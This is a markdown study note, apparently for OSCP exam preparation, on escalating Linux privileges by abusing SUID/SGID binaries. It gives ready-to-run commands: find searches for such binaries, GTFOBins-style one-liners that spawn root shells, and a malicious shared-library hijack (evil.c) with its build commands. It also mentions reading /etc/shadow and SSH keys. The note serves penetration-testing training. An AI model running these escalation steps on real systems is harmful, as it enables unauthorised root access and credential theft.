---
title: SUID / SGID abuse
description: Find and abuse SUID/SGID binaries to run code as the file owner (often
  root) via GTFOBins, shared-library hijacks, or user-controlled behavior.
tags:
  - oscp
  - techniques
  - linux
  - privilege-escalation
  - suid
  - gtfobins
---

# SUID / SGID abuse

[[OSCP/04-Linux-Escalation/README|Phase guide]] · [[OSCP/04-Linux-Escalation/Linux-Privilege-Escalation|Privesc overview]]

A SUID binary runs with its **owner's** privileges (SGID: its group). If that owner is root and the binary can be steered to run commands, read files, or load your code, you escalate.

## Find them

```bash
find / -perm -u=s -type f 2>/dev/null                 # SUID binaries
find / -type f -user root -perm -4000 2>/dev/null     # root-owned SUID
find / -perm -2000 2>/dev/null                        # SGID binaries
find / -perm -6000 2>/dev/null                        # SUID+SGID
```

## Abuse known binaries (GTFOBins)

Look each unusual SUID binary up on [GTFOBins](https://gtfobins.github.io/) under the **SUID** function. Examples:

```bash
./bash -p                                   # if bash itself is SUID (-p keeps euid)
/usr/bin/php7.2 -r "pcntl_exec('/bin/bash', ['-p']);"   # SUID php -> root shell
./find . -exec /bin/sh -p \; -quit          # SUID find -> shell
./nmap --interactive                        # legacy SUID nmap -> !sh
```

Binaries that only read files as root (e.g. a SUID `apache2 -f <file>` reading a line, or SUID `cat`/`cp`) still let you read `/etc/shadow` or SSH keys.

## Shared-library hijack of a SUID binary

If a SUID binary loads a library from a writable path (check `ldd`), drop a malicious `.so`:

```c
// evil.c
#include <stdlib.h>
void _init(){ setuid(0); setgid(0); system("/bin/bash -i"); }
```

```bash
ldd /path/to/suid_binary                                 # find a writable/relative library path
gcc -shared -fPIC -nostartfiles -o /writable/lib.so evil.c
/path/to/suid_binary                                     # loads your library as root
```

## Custom SUID binaries

Decompile or `strings` a non-standard SUID binary — it may call another program by relative name (PATH hijack, see [[OSCP/04-Linux-Escalation/Writable-Paths-and-PATH|writable paths]]) or run a shell command you can influence.

## Reading mode bits

A leading `4` = SUID, `2` = SGID, `6` = both. In symbolic output, lowercase `s` includes the execute bit; uppercase `S` means execute is absent. Confirm the owner (`ls -la`) — SUID only matters if the owner is privileged. Prove root with `id` after the abuse.
